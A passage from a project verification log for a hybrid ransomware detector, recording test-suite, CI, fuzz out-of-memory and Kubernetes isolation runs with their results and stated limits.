| Check | Result |
|---|---|
| Safe suite, one independent run | **2,295 passed, 0 failed, 8 skipped, 4 deselected**, 610.86 s |
| Warnings | One existing Starlette TestClient/httpx deprecation; zero ResourceWarnings. A loopback test-server exception header appeared without a traceback; no pytest failure |
| Skips | GUI opt-in, Restart Manager, system ELF, box-js, OpenCV, Windows Job Object, Linux `/proc`, platform-specific libproc case; no Kubernetes render test skipped |
| Ruff (all tracked Python files), mypy (69 files), bandit medium/high gate including deploy | Passed; mypy retains informational untyped-body notes |
| `python -m pip check` | No broken requirements found |
| Overview facts | `facts.py` JSON equals committed `src/facts.json` |
| Git connectivity | Passed; dangling historical objects preserved |
| Diff whitespace | Removed one trailing blank line in overview source; final working-tree comparison against `3e5a3f2` passes |
| Publication contents | Bounded heuristic review of 180 unpushed commits, 876 blobs and all three historical PDF versions found no concrete secret/private-material blocker; not exhaustive |
| Remote evidence | Fetched origin and inspected GitHub PRs/runs; latest CI remains on `3e5a3f2`, not this branch |

No restricted fuzz campaign, runaway-memory reproduction, real samples, CI,
Linux/Windows execution, Docker, cluster or real external-service validation.
The existing test network guard applies in the pytest process; it is not a
separate network sandbox for spawned workers. The independent read-only review
was subsequently assessed and the development branch was published without
triggering CI. The [publication brief](tasks/github-publication-2026-11-22.md)
records remote SHA verification and the remaining merge/release limitations.

## 17. Cross-platform CI before the merge to main (2026-11-23, Claude Code)

Workflows started by manual dispatch on the development branch, as the owner
directed; no pull request until they passed, so no fuzz campaign started.
`parser-fuzz` is now manual-dispatch only (owner decision); 27.5 / B4 is unchanged.

First run on `ffe148e` (tests 45204545196, quality 45204552876, docker
45204559428): docker passed; the rest failed. Causes and fixes:

| Failure | Cause | Fix |
|---|---|---|
| dependency-audit | `opentelemetry-api` 1.45.1, CVE-2026-126360 | 1.45.2 in `requirements.lock` and `requirements-server.lock` (`665ad47`) |
| Windows collection | `socketserver.UnixStreamServer` missing | Unix-socket stand-in defined only where it exists (`0ff6f1e`) |
| Ubuntu / Python 3.9 | `ubuntu-latest` is Ubuntu 26.04 without Python 3.9 | that job on `ubuntu-24.04` (`827a15e`) |
| Linux: about 30 failures, Tk segfault, job time-out | `tests/test_evaluation_tools.py` ran `_init_worker()` in the pytest process, which set RLIMIT_AS (soft and hard) for the rest of the run | the worker memory limit is not applied to the test process (`1d41b0d`) |
| macOS: 4 scans `partial` | no zbar on the runners, so the QR layer was down (fail closed) | zbar installed in `tests.yml`; setuptools for `test_packaging` (`d9761ee`) |
| Windows: 20 failures, 11 errors (3.9) | test portability: path separators, CRLF, SIGKILL, POSIX stand-ins, cp1252 output, `PipeConnection`, thread timing, test ids over the Windows environment limit; editable-install package lookup in the coverage job | test-side fixes, no product code changed (`bc9bea5`) |

Final run on `bc9bea5` (tests 45215639383, quality 45215645406, docker
45215654007): **all jobs passed**: tests on Ubuntu (3.12; 3.9 on 24.04), Windows
and macOS (3.9 and 3.12); quality (lint and types, coverage, dependency audit,
regression corpus); docker deployment. Local safe suite on `bc9bea5` (macOS,
Python 3.14): **2,317 passed, 8 skipped, 0 failed**.

Not run: fuzz campaigns (restricted), Kubernetes cluster, real samples, real
external services. Release readiness is unchanged by this section.

## 18. Post-release review (2026-11-27, Claude Code)

Branch `review/remaining-issues-2026-11-27` from `da7d6c9`; macOS arm64, Python
3.14.2. Findings and commits: FINDINGS_REGISTER (PR-W1, PR-W2, PR-A1, PR-C1,
PR-S1, PR-R1, PR-D1; open PR-M1; suspicions PR-S2, PR-Q1, PR-F1).

| Check | Result |
|---|---|
| Safe suite at `5904898` (command of section 11) | **2,316 passed, 0 failed, 8 skipped, 4 deselected**, 606 s, 0 ResourceWarnings; the usual 8 platform skips |
| Each new regression test against the code before its fix | failed (5 reply shapes; the parallel stale snapshot; the API RTLO name; the linked canary folder; the flaky CAPE poll) |
| ruff (tracked files), mypy (69 files), bandit gate | clean |
| Not run here, by rule | `tests/test_fuzz_parsers.py` (its seeds are shared with the failed Atheris campaigns) and the runaway-allocation test (a deliberate spike past 1 GB on an 8 GB host). Both ran and passed in every `tests.yml` job at `da7d6c9`: no skip or failure for either in the run log |
| Not run anywhere | Atheris campaigns and OOM artifact replay (27.5 / B4, VM only), real CAPE/VirusTotal/LLM, a cluster |

CI for this branch: see the pull request.


## 19. B4 investigation and open findings (2026-11-27, second pass, local runs)

Commits on `review/remaining-issues-2026-11-27` after `6c42dc8`, run locally
before they were pushed (CI evidence: section 21); macOS 27.2 arm64, Python 3.14.2,
`DYLD_FALLBACK_LIBRARY_PATH=/opt/homebrew/lib` (without it zbar is not found and
QR-dependent tests read `partial`). Details: [brief](tasks/b4-and-open-findings-2026-11-27.md).

| Check | Result |
|---|---|
| Safe suite at `11144b8` (B4-O1, B4-P1, PR-S2, PR-Q1, PR-F1): `pytest -p no:cacheprovider -q -rfE -rs --tb=short -o faulthandler_timeout=300 --ignore=tests/test_fuzz_parsers.py --deselect tests/test_workers.py::test_memory_limit_stops_runaway_allocation tests` | **2,332 passed, 0 failed, 8 skipped, 1 deselected**, 602 s, exit 0; the usual 8 platform skips |
| Safe suite at `1c7a1f7` (adds AR-1, RV-O1, RV-O2, RV-L1), same command | **2,337 passed, 0 failed, 8 skipped, 1 deselected**, 600 s, exit 0 |
| Each new regression test against the code before its fix | failed: OLE cap (2 of 4; the 2 content tests pass either way), PDF page memory (2), CAPE size (2), restore race (3), monitor restart (1), AR-1, RV-O1, RV-O2, RV-L1 (2) |
| ruff (excluding the private `.arena/`), mypy (70 files), bandit gate | clean |
| B4 probes (inert, bounded at 4 MiB declared / 8 pages of 2 MiB) | see the brief, section 2; no fuzzing, no artifact, no allocation over about 25 MiB |
| Not run, by rule | `tests/test_fuzz_parsers.py`, the runaway-allocation test, Atheris campaigns, artifact replay (VM procedure in the brief); real CAPE/VirusTotal/LLM; a cluster; Windows and Linux (CI after upload) |

## 20. Follow-up: open findings and B4 review (2026-11-27, local runs)

Same host and command as section 19. Details: [brief, section 8](tasks/b4-and-open-findings-2026-11-27.md#8-follow-up-pass-owner-request-2026-11-27).

| Check | Result |
|---|---|
| Safe suite at `071d780` (all code of the follow-up except `648a80b`) | **2,350 passed, 0 failed, 8 skipped, 1 deselected**, 608 s, exit 0; the usual 8 platform skips |
| After `648a80b` (AR-2 message and tests, DEPLOYMENT.md, CHANGELOG): every test that imports the API server or reads `docs/` or the changelog (23 files) | 543 passed |
| ruff (excluding `.arena/`), mypy (70 files), bandit with the CI arguments | clean at `648a80b` |
| New regression tests against the code before their fix | failed: AR-2 (2), AR-3 (3), RV-L2 (2), RV-V1 (2), RV-C1 (1, with the shared-thread layout), OLE table choice and unknown size (2, against `2a6f76c`), CAPE over the limit (2) |
| OLE differential, original vs bounded `_open` (generated, inert) | 300/300 valid and 1,482/1,500 mutated files identical (bytes and `parsing_issues`); the other 18 read past the file in the original |
| PDF release cost, benign local PDFs with object streams (1 to 231 pages) | 2.3 to 99 ms, no measurable change; peak equal or lower |
| B4-O2 probe (DIFAT repeats, 512-byte sectors, at most 160 repeats) | 19.9 MiB, 4.05 s: time-bound |
| Not run, by rule | as section 19 |

## 21. CI on pull request #49 (2026-11-27)

Every push of `review/remaining-issues-2026-11-27` after section 20 ran the
`tests`, `quality` and `docker` workflows (11 checks). The parser-fuzz workflow
was not dispatched. Code last changed in `648a80b`; the later commits are
documentation.

| Head | Result | Runs (tests, quality, docker) |
|---|---|---|
| `c17c4a8` | 11/11 passed | 46001387006, 46001387045, 46001387002 |
| `64db93f` | 11/11 passed | 46004699224, 46004699280, 46004699243 |
| `162caf9` | 11/11 passed | [46057763815](https://github.com/Abdelrahman-El-Maghraby/hybrid-ransomware-detector/actions/runs/46057763815), [46057763841](https://github.com/Abdelrahman-El-Maghraby/hybrid-ransomware-detector/actions/runs/46057763841), [46057763824](https://github.com/Abdelrahman-El-Maghraby/hybrid-ransomware-detector/actions/runs/46057763824) |

The tests jobs cover Ubuntu (Python 3.12 and 3.9), macOS arm64 and Windows x64
(Python 3.12 and 3.9) with synthetic inputs. They do not cover B4 (VM only),
real samples, real CAPE/VirusTotal/LLM services, a Kubernetes cluster, ARM64
Linux or Windows, or Intel macOS. Later heads: see the pull request.

## 22. CI on main after merging pull request #49 (2026-11-27)

Merge commit `501feab` has the same tree as `ab7f2d8`, the last head of pull
request #49 (11/11 passed, tests run 46072019783).

| Workflow | Run | Result |
|---|---|---|
| tests | [46073839642](https://github.com/Abdelrahman-El-Maghraby/hybrid-ransomware-detector/actions/runs/46073839642) | attempt 1: Windows 3.12 failed, the other five jobs passed; attempt 2 (failed job only, owner-approved): passed |
| quality | [46073839638](https://github.com/Abdelrahman-El-Maghraby/hybrid-ransomware-detector/actions/runs/46073839638) | passed |
| docker | [46073839632](https://github.com/Abdelrahman-El-Maghraby/hybrid-ransomware-detector/actions/runs/46073839632) | passed |

- Attempt 1, Windows 3.12: 2,237 passed, 101 skipped, 44 errors. All 44 came
  from one `kubectl kustomize deploy/kubernetes/base` call that exceeded its
  60-second limit in the module fixture `base` of `tests/test_kubernetes.py`;
  pytest reported that one failure for every test using the fixture. The
  intel-overlay tests, which render `base` again, passed in the same job. The
  runner was slow throughout: the test step took 18:07, against 15:05 on the
  pull request run with the same runner image.
- Attempt 2, Windows 3.12: 2,281 passed, 101 skipped, 0 errors (11:14).
- Conclusion: the successful rerun on the identical tree supports a transient
  stall on the hosted Windows runner, but the exact cause remains unconfirmed.
  No code or manifest change. If it recurs, the render call has no retry, so
  one stall errors every test that uses the fixture.

## 23. Repository readiness review before publishing (2026-11-28, local runs)

Branch `codex/repo-readiness-2026-11-28`, created from
`docs/main-ci-rerun-2026-11-28` at `8b5c12d` (base `main` at `501feab`).
Code last changed in `8b5c12d`: the Arabic password labels in
`detectors/mail_analyzer.py` and the Arabic test strings in five test files are
now written as Unicode escapes. The compiled regex and the test values are the
same strings as before. Host: macOS arm64, Python 3.14.2, project `.venv`,
`PYTHONDONTWRITEBYTECODE=1`, `DYLD_FALLBACK_LIBRARY_PATH=/opt/homebrew/lib`.

| Check | Result |
|---|---|
| Safe suite with coverage at `8b5c12d`: `python -B -m pytest -q -rfEs --tb=short -p no:cacheprovider --cov --cov-report=term` | **2,374 passed, 0 failed, 8 skipped**, 668 s, exit 0; coverage 92.73 % (floor 85 %); the usual 8 platform and optional-tool skips; one third-party Starlette deprecation warning |
| `python -B test_smoke.py` | all smoke tests passed |
| `ruff check --no-cache .` (ruff 0.17.3) | clean |
| `mypy` (mypy 2.4.0) | no issues in 70 source files |
| `bandit -q -r engine detectors core api aegis_gui tools RansomwareScanner.py deploy -ll` (bandit 1.9.4) | no medium or high findings |
| Arabic-script scan of every file in the pushed tree, read from Git blobs (419 paths: 405 text, 14 binary), plus PDF text extraction, the two RAR fixtures and the commit messages of the branch | no Arabic-script character in names, text, PDF text or commit messages; the same scan finds the 8 former literals in `501feab`. The 11 PNG screenshots are not text-scanned and are unchanged by this branch |
| Raw bidi and format characters (Unicode category Cf) in tracked text files | none |
| Relative links and anchors in the 58 tracked Markdown files | 0 broken (checker verified against planted bad links) |
| External links (26 URLs) | 25 answer 200; LinkedIn answers 999, its usual reply to automated clients |
| Diagrams: `build_diagrams.py` run on a copy of `docs/architecture/` at `8b5c12d` | layout checks pass; the 11 SVGs and the HTML page are byte-identical to the committed ones |
| Diagrams against the code | every file path, class and callback the definitions and `docs/architecture/README.md` name exists; `default_pipeline()` gives the documented order, 22 layer objects from 19 subclasses, 5 heavy layers; `Signals` has 19 typed signals. Code changes after `648a80b` (the last recheck) are the escapes only, so no drawing changed |

README: the project tree now names `engine/helper_processes.py`,
`detectors/ole_limits.py`, `tools/splits.py` and `tools/refresh_locks.py`.
Detection weights, thresholds, inspection coverage and the result schema are
unchanged.

Not covered: Arabic text inside images, untracked local files (`.venv/`, build
outputs, caches) and earlier Git history, which still holds the former
literals and is not rewritten. Not run, by rule: B4 validation (isolated VM
only), fuzz campaigns and real samples. CI for this branch: see the pull
request.

## 24. Fuzz out-of-memory attribution (2026-11-30, local runs)

`fuzz/oom_trace.py` samples the harness's resident memory every 0.1 s and, on
each rise past `AEGIS_FUZZ_TRACE_MB` (default 3072), prints the selected target
and every thread's Python stack. `parser-fuzz` uploads finding inputs as a
separate artifact kept for 90 days.

| Check | Result |
|---|---|
| Suite with coverage (macOS, Python 3.12): `python -B -m pytest -q -p no:cacheprovider --cov` | **2,382 passed, 0 failed, 8 skipped**, 621 s, exit 0; coverage 92.73 % (floor 85 %) |
| `tests/test_fuzz_oom_trace.py` after the review follow-up (real sampling thread) | 9 passed; fake memory readings only, no real allocation |
| `ruff check --no-cache .`, `mypy`, `bandit ... -ll` | clean; no issues in 70 source files; no medium or high findings |
| Harness syntax (`fuzz_b4.py`, `fuzz_parsers.py`) and `fuzz.yml` YAML | parse |

Not run, by rule: Atheris campaigns (isolated VM or manual CI dispatch only), so
the trace output in a real out-of-memory stop is not yet observed. Detection
weights, thresholds, inspection coverage and the result schema are unchanged.

## 25. PR-M1: helper programs and the worker memory limit (2026-11-30, local runs)

Options A and B. Windows: the worker's Job Object also sets
`JOB_OBJECT_LIMIT_JOB_MEMORY` with the same size, so the worker and the helpers
that join its job share one total. macOS: the watchdog adds the memory of the
tracked helpers that are still the same process (`Descendants.live_pids`).
Linux is unchanged (option C, documented in the threat model).

| Check | Result |
|---|---|
| Suite with coverage (macOS arm64, Python 3.12) | **2,387 passed, 0 failed, 10 skipped**, 632 s, exit 0; coverage 92.73 %. The two new skips are the real checks below |
| New unit tests (fakes, no real allocation): job flags and `JobMemoryLimit`; worker 1.5 GB + helper 1 GB over a 2 GB limit, worker alone not; a vanished helper counts 0; no tracker = worker only; `live_pids` leaves out a reused pid | pass |
| `test_job_object_caps_the_worker_and_its_helpers_together` (real Job Object: 250 MB held, a child asking 250 MB under a 400 MB job) | Windows CI only; see the pull request |
| `test_macos_watchdog_counts_a_helper_that_allocates` (inert helper growing to 2 GB, worker limit 1024 MB) | macOS CI runner only (`CI` set); skipped on the development Mac by rule |
| `ruff check --no-cache .`, `mypy`, `bandit ... -ll` | clean; no issues in 70 source files; no medium or high findings |

Behaviour change to note: a file whose helpers legitimately use a lot of memory
(a large 7-Zip extraction, OCR) can now reach the limit that the worker alone did
not, and end as `scan_failed` with a memory reason. Detection weights, thresholds,
inspection coverage and the result schema are unchanged.

## 26. Quality audit fixes (2026-11-30, local runs)

Findings and the open list: [audit-2026-11-30](tasks/audit-2026-11-30.md).

| Check | Result |
|---|---|
| Suite with coverage (macOS arm64, Python 3.12), before the raw-character fix in one new test | 2,396 passed, 1 failed (`test_no_tracked_text_file_holds_a_raw_bidi_character`: a raw U+2067 in `tests/test_audit_engine_fixes.py`), 8 skipped, 620 s; coverage 92.72 % |
| After the fix: `tests/test_audit_engine_fixes.py`, `tests/test_printable_names.py` | 10 passed |
| New tests against the old code | fail as expected (engine 6 of 6, detectors 4 of 5; the fifth pins the unchanged `.msg` skip count) |
| `ruff check --no-cache .`, `mypy`, `bandit ... -ll` | clean; no issues in 70 source files; no medium or high findings |

Detection weights, thresholds and the result schema are unchanged. Inspection
coverage changes only where a budget now stops work that could not finish
(embedded Outlook items past 50 attachments or 100 MiB, `spinCount` over the
ECMA-376 maximum); both are reported as skipped.

## 27. Open audit findings fixed (2026-12-02, local runs)

A4, A5, A7, E7 and D5 to D10 of [audit-2026-11-30](tasks/audit-2026-11-30.md);
E4 and D11 stay open.

| Check | Result |
|---|---|
| Suite with coverage (macOS arm64, Python 3.12) | **2,405 passed, 0 failed, 8 skipped**, 627 s, exit 0; coverage 92.73 % |
| New tests against the old code (A4, A5, D5 to D10) | fail as expected where checked (D8, D9 by stash); A7 and E7 are refactors covered by the existing API, metrics and sandbox tests |
| `ruff check --no-cache .`, `mypy`, `bandit ... -ll` | clean; no issues in 70 source files; no medium or high findings |

Detection weights, thresholds and the result schema are unchanged (`script_analysis`
gains an optional `not_checked` key). Scans of large installers, notebooks and
scripts, and of archives with an encrypted member after the 200th, can now read
partial or locked where they read complete.

## 28. B4 validation on GitHub-hosted runners (2026-12-02)

The [VM guide](tasks/b4-vm-validation-guide.md) steps 6.1 to 6.6, run by the
`b4-validation` workflow on Ubuntu 24.04 x86_64 runners (4 vCPU, 16 GB, deleted
after each job). Revisions: `base` = `673acdc`; `b4only` = `673acdc` +
`63658a3`, `2a6f76c`, `29f2206`; `head` = `main` at dispatch. Runs
[46767387658](https://github.com/Abdelrahman-El-Maghraby/hybrid-ransomware-detector/actions/runs/46767387658)
(probes and all campaigns; one job re-run after a PyPI download hash mismatch) and
[46778951882](https://github.com/Abdelrahman-El-Maghraby/hybrid-ransomware-detector/actions/runs/46778951882)
(fixed 6.6 replay, 6.4 at 1024 MB). Only text evidence was kept.

| Step | Result |
|---|---|
| 6.1 repair tests | passed on `b4only` and `head`; `b4only` dependency diff empty |
| 6.3 OLE `ole-loop-512m.doc` (peak RSS) | `base` 1,373,708 KB; `b4only` 188,684 KB; `head` 188,352 KB; control 188,688 to 190,156 KB; all exit 0 |
| 6.3 PDF `pdf-12x64m.pdf` | `base` 1,044,664 KB; `b4only` 389,328 KB; `head` 389,580 KB; control 194,744 to 195,188 KB. Above the guide's estimate (250 MB): one 64 MB page decoded plus its text, not all twelve |
| 6.4 product path at 512 MB | every control failed on every revision: no worker started (OpenBLAS threads under `RLIMIT_AS`); failed closed. Recorded as WM-1 |
| 6.4 at 1024 MB (calibrated) | controls pass. `base` OLE: `scan_failed` ("can't start new thread"), Medium, parent healthy (exit 0). `b4only` and `head`: normal results. The PDF fits within 1024 MB on every revision |
| 6.5 campaigns, one hour each | `b4`/`b4only` 1,605,963 runs, peak 287 MB; `b4`/`head` 2,091,230 runs, 295 MB; `parsers`/`b4only` 1,489,825 runs, 290 MB; `parsers`/`head` 1,502,440 runs, 280 MB. All exit 0, no finding files |
| 6.5 on `base` (6.6) | out-of-memory stops in both groups: run 1 at 4,421 and 4,412 MB; run 2 `b4` at 4,157 MB, `parsers` a timeout input (peak 1,829 MB) |
| 6.6 replay at 512 MB | `oom-dddf...` (3,253 bytes, target 3 macro-doc): `base` OOM 621 MB, `b4only` 248 MB exit 0, `head` 249 MB exit 0. `timeout-4a96...` (3,196 bytes, target 5 `.msg`): `base` OOM 630 MB, `b4only` 239 MB exit 0, `head` 240 MB exit 0 |

Conclusion (guide section 8, second wording): candidate repairs validated; a
reproduced OOM is removed by them; historical inputs not available; historical
cause not confirmed. The corpus hashes differ between revisions (the seed
generator changed after `673acdc`), so the campaigns are not compared with each
other; the attribution rests on the replay. The first run's `base` inputs (targets
4 macro-xls and 5 `.msg`) were replayed only on `base` because of a script fault,
fixed in pull request #60. Not covered: macOS and Windows, real samples.

## 29. WM-1: worker memory minimum on Linux (2026-12-05, local runs)

`engine/validation.py` refuses `WORKER_MEMORY_MB` from 1 to 1023 on Linux when
isolation is on; the floor (1024) is the smallest limit section 28 measured to work.

| Check | Result |
|---|---|
| `tests/test_worker_memory_minimum.py` (platform set per test) | 1, 512, 1023 refused on Linux; 0, 1024, 2048 pass; 512 passes on macOS and Windows and with `ISOLATE_SCANS=0` |
| New tests against the old code | fail (no check) |
| Configuration, worker and isolation tests (macOS arm64, Python 3.12) | 337 passed, 5 skipped |
| `ruff check --no-cache`, `mypy` | clean |

Not covered: a measurement of the exact floor on Linux between 512 and 1024, and
the floor on other BLAS builds.

## 30. D11: package streams and the byte budget (2026-12-05, local runs)

`detectors/container_extractor.py` counts each decompressed `.pkg` stream once,
whether or not its cpio can be read; an entry or stream over the budget uses it up.

| Check | Result |
|---|---|
| 20 Payload entries over one 900 KiB gzip range, budget 1 MiB | decompression requested: 20 MiB before, about 1.1 MiB after; every stream reported unreadable |
| Normal package total | the two streams plus the other entries, each once |
| New budget test against the old code | fails (20,971,520 bytes requested) |
| Container, archive, limit, regression-corpus and package tests (macOS arm64, Python 3.12) | 146 passed |
| `ruff check --no-cache`, `mypy` | clean |

Detection weights and the result schema are unchanged. Not measured: the time saved
on a real hostile package.

## 31. E4: one VirusTotal pace per install (2026-12-05, local runs)

`core/http.py` `SharedRateLimiter`: the next allowed time is kept in
`virustotal.pace` next to the result cache, under a file lock.

| Check | Result |
|---|---|
| Two limiters on one file (fake clock), 4 a minute | second waits 15 s (before: 0); five waiters queue at 0, 15, 30, 45 and 60 s |
| Two real Python processes, 20 a minute | first waits 0 s, second waits between 0 and 3 s |
| Damaged file, value 10 h ahead, missing folder | not trusted; the process paces itself |
| `tests/test_shared_vt_pace.py` and every test file that mentions VirusTotal (macOS arm64, Python 3.12) | 6 passed; 622 passed, 1 skipped |
| `ruff check --no-cache`, `mypy` | clean |

Not covered: Windows locking (`msvcrt.locking`) is run only by the Windows CI job.

## 32. Kubernetes: first `verify-cluster.sh` run (2026-12-05, local kind cluster)

Revision `4eda92f` (main), images built from it with `docker build --target
server` and `--target proxy`, loaded with `kind load docker-image`.

| Item | Value |
|---|---|
| Cluster | kind 0.33.0 on Docker Desktop (macOS arm64), one node, Kubernetes 1.37.0, containerd 2.3.4, kindnet (NetworkPolicy enforced), `local-path` storage (`ReadWriteOncePod` claims bound), kubelet `podPidsLimit: 512` |
| Deployment | base plus `components/intel`, namespace `aegis-verify` (`restricted` enforced), test CA, test tokens, empty intel credentials (no external service contacted) |
| Deviation from the base | the node has about 3.8 GiB: analysis memory 2 GiB (base 6 GiB), `AEGIS_API_MAX_CONCURRENT_SCANS=1`, `AEGIS_API_SPARE_WORKERS=1`, `WORKER_MEMORY_MB=1024`; set in the test overlay only |
| Command | `verify-cluster.sh --control-namespace aegis-verify-control --drift-test --restart-test` with `--image-digest` and `--proxy-digest` |
| Result | **every check passed, exit 0** |

| Area | Observed |
|---|---|
| Images | every analysis and intel container, init containers included, ran the build under test, before and after both restarts |
| Isolation gate (inside analysis) | uid 10001, no capabilities, no-new-privileges, seccomp, read-only root, no service-account token, content read-only; intel 9443 reachable (positive control); the internet, IPv6, the metadata address, external and cluster DNS and the Kubernetes API blocked |
| Secrets | analysis sees its token only; the proxy its certificate only; intel its credentials and token, not the TLS key; the intel proxy its certificate only |
| API over TLS | `/health` 200, `/version` 401 without or with a wrong token, `/ready` 200, inert text file Clean (external services off), one byte over 50 MiB: the API's JSON 413 |
| Intel | 200 with analysis's token, 401 with a wrong one, unreachable with another certificate name |
| Controlled network | control Pod reaches its listener and cluster DNS (positive controls); analysis does not reach the listener; a control Pod cannot reach intel; intel cannot reach analysis 8443 while a control Pod can |
| Drift | a DNS-egress policy took analysis out of service in 20 s; Ready again 41 s after its removal |
| Intel restart | analysis's call failed (unreachable) instead of hanging; analysis stayed Ready and scanned; intel state marker survived; same address answered 200; shutdown 16 s |
| Analysis restart | state marker survived, `/tmp` new, rule-pack version unchanged; shutdown 2 s |

Findings from the run:

- **Image ID of a kind-loaded image.** The first run stopped at the image check,
  as designed: with Docker's containerd image store, `docker image inspect .Id`
  (the image index digest) is not what the kubelet reports (an import name's
  digest or the config digest). The node's `crictl inspecti` gave both IDs that
  the script then accepted. [KUBERNETES](KUBERNETES.md) step 1 now shows that
  command; the script is unchanged.
- **`local-path` ignores `fsGroup`.** Claim roots are root-owned with mode 0777;
  `prepare-state` passes because of that, not because of `fsGroup`. Recorded under
  Storage in [KUBERNETES](KUBERNETES.md).

Not run: the content update with a test-signed pack (step 5), shutdown during a
scan, two concurrent scans, certificate rotation, the base memory of 6 GiB, other
network plugins and CSI drivers, more than one node. The cluster, images and test
secrets were deleted after the run.

## 33. Kubernetes: two nodes, content update, rotation, shutdown during a scan (2026-12-07, local kind cluster)

Revision `9881209` (main) plus the `verify-cluster.sh` changes below, images
built from it and loaded with `kind load docker-image`; image IDs read from the
nodes with `crictl inspecti` (KUBERNETES step 1).

| Item | Value |
|---|---|
| Cluster | kind 0.33.0, one control-plane node and one worker (Pods ran on the worker, cluster DNS on the control plane), Kubernetes 1.37.0, kindnet, `local-path`, `podPidsLimit: 512` |
| Deployment | base plus `components/intel`, test CAs and tokens, `RULEPACK_PUBLIC_KEYS` set to a test key |
| Deviation from the base | analysis memory 2.5 GiB (base 6 GiB), `AEGIS_API_MAX_CONCURRENT_SCANS=2`, `AEGIS_API_SPARE_WORKERS=1`, `WORKER_MEMORY_MB=1024`; test overlay only |

| Check | Result |
|---|---|
| Full `verify-cluster.sh` (control namespace, drift, restart), final run after every change below | every check passed, exit 0 (86 PASS) |
| Content update, step 5: pack 2026.12.07 signed by the trusted test key | installed; after the restart test the API reports `rule pack 2026.12.07`, and it survives the Pod's replacement |
| Content update: newer pack 2026.12.08 signed by another key | refused ("signature does not match any trusted key"), the old content stays active, analysis scaled back to one |
| Shutdown during a scan: 45 MB inert text upload, analysis Pod deleted 2.5 s after the start | the reply came at 5.5 s (200, Clean), the Pod ended at 6.8 s: the scan finished before shutdown |
| Two concurrent scans (45 MB of text and 45 MB of random bytes) | both 200; analysis `memory.peak` 665 MiB (idle 258 MiB), limit 2.5 GiB. Both `partial`, as expected above 20 MiB (fuzzy layer size limit) |
| Rotation (1): new intel leaf from the same CA, intel restarted | 200; analysis not restarted |
| Rotation (2): old and new CA in `aegis-intel-ca`, then a leaf from the new CA | the kubelet updated the mounted bundle after 57 s; during intel's restart 56 calls returned 200 and one timed out (the `Recreate` gap); no certificate error |
| Rotation (3): leaf from an untrusted CA | `unreachable`; 200 again once the working leaf was restored |
| API certificate (`aegis-tls`) from the new CA, analysis restarted | `/health` 200 with the new CA; curl refuses the old CA (exit 60) |

Script changes found by these runs (`deploy/kubernetes/verify-cluster.sh`,
`tests/test_kubernetes.py`):

- **Positive control of the listener**: failed in 2 of 5 runs on the two-node
  cluster although a manual check right after reached the listener, and passed
  12 of 12 in a copy with extra logging: a first connection to a new listener or
  Service can be missed. It is now retried up to five times, and a miss is
  `INCONCLUSIVE` (exit 3) as documented, no longer `FAIL`. Fixed script: 5 of 5
  passes.
- **Intel restart**: deleting the intel Pod let the ReplicaSet start a
  replacement at once; on two nodes it was Ready about 7 s after the deletion,
  inside the client's 15 s time-out, so "intel is away" was never observed
  (`INCONCLUSIVE` in 3 of 3 runs) and the printed "shutdown" time (95 to 103 s)
  was the polling loop. The test now scales intel to zero, checks the outage, and
  scales it back (the exit clean-up also does, if the run stops); the shutdown
  time is measured on its own (1 to 2 s). Fixed script: passed in 4 runs.

Not run: the base memory of 6 GiB (Docker Desktop has about 3.8 GiB), other
network plugins (Calico, Cilium) and CSI drivers. The cluster, images, test keys
and secrets were deleted after the run, and `kind` was uninstalled.

## 34. Kubernetes: Calico instead of kindnet (2026-12-07, local kind cluster)

Revision `cdd5782` (main), images built from it and loaded with `kind load
docker-image`.

| Item | Value |
|---|---|
| Cluster | kind 0.33.0, two nodes, Kubernetes 1.37.0, default CNI disabled, Calico v3.33.1 from its official manifest (`calico-node` on both nodes), Pod range 192.168.0.0/16, `local-path`, `podPidsLimit: 512` |
| Deployment | base plus `components/intel`, as in section 32 (analysis 2 GiB, one concurrent scan) |
| Command | `verify-cluster.sh --control-namespace --drift-test --restart-test`, twice |
| Result | **every check passed, exit 0, both runs** (86 PASS each) |

Under Calico the isolation gate blocked every probe at start-up; the control
Pods reached their listener and cluster DNS (positive controls) while analysis
did not; intel was reachable only from analysis and could not reach analysis
8443; the DNS-egress drift policy took analysis out of service in 21 and 26 s,
and it was Ready again 35 s after the removal; both restart tests passed. Calico
translates the intel Service address before policy, as the K8S-1 assumption
requires (the 200 check).

Not run: the base memory of 6 GiB (this Mac has 8 GiB of RAM in all, Docker
Desktop about 3.8 GiB), Cilium and other plugins, CSI drivers other than
`local-path`. The cluster, images and test secrets were deleted, and `kind` was
uninstalled.

## 35. Kubernetes: base resources, Cilium and a CSI driver (2026-12-07, GitHub-hosted runners)

Revision `b10c736` (main `5229f70` plus the runner workflow; no change to the
manifests or `verify-cluster.sh`), workflow `k8s-verify`
(`.github/workflows/k8s-verify.yml`, `.github/k8s/run.sh`), run 47726624682.
Each job ran on its own disposable runner and built the images from the revision.

| Item | Value |
|---|---|
| Runner | GitHub-hosted `ubuntu-24.04`, x86_64, 4 CPU, 16 GB RAM, deleted after the job |
| Cluster | kind 0.33.0, two nodes (Pods ran on the worker: 4 CPU and 15.6 GiB allocatable), Kubernetes 1.37.0, containerd 2.3.4, default CNI disabled, `podPidsLimit: 512` on both nodes |
| Network plugins | Calico v3.33.1 (official manifest), Cilium 1.20.5 (Helm chart, `ipam.mode=kubernetes`, with kube-proxy) |
| Storage | kind's `local-path`, or `csi-driver-host-path` v1.19.0 (a CSI driver, `fsGroupPolicy: File`) with external-snapshotter v8.7.1 and class `csi-hostpath-sc`; every claim `ReadWriteOncePod` |
| Deployment | base plus `components/intel`, **base resources unchanged**: analysis 6 GiB request and limit, `AEGIS_API_MAX_CONCURRENT_SCANS=2`, `AEGIS_API_SPARE_WORKERS=2`, `WORKER_MEMORY_MB=2048`; test CAs, tokens and empty intel credentials created on the runner, never uploaded |
| Command | `verify-cluster.sh --control-namespace --drift-test --restart-test --yes`, then two concurrent 45 MB inert scans |

| Job | `verify-cluster.sh` | Two concurrent scans (48.4 MB text, 47.2 MB random bytes) | analysis `memory.peak` (idle, after the scans) |
|---|---|---|---|
| Calico, local-path | exit 0, 86 PASS | 200 Clean, 200 Low; 7.8 s | 337 MiB, 640 MiB |
| Calico, csi-hostpath | exit 0, 86 PASS | 200 Clean, 200 Low; 10.8 s | 329 MiB, 630 MiB |
| Cilium, local-path | exit 0, 86 PASS | 200 Clean, 200 Low; 10.2 s | 341 MiB, 639 MiB |
| Cilium, csi-hostpath | exit 0, 86 PASS | 200 Clean, 200 Low; 10.4 s | 336 MiB, 640 MiB |

In every job: no FAIL and no INCONCLUSIVE; both Deployments were Ready 33 to 40 s
after the apply; `memory.max` was 6 GiB and `memory.events` showed no `high`,
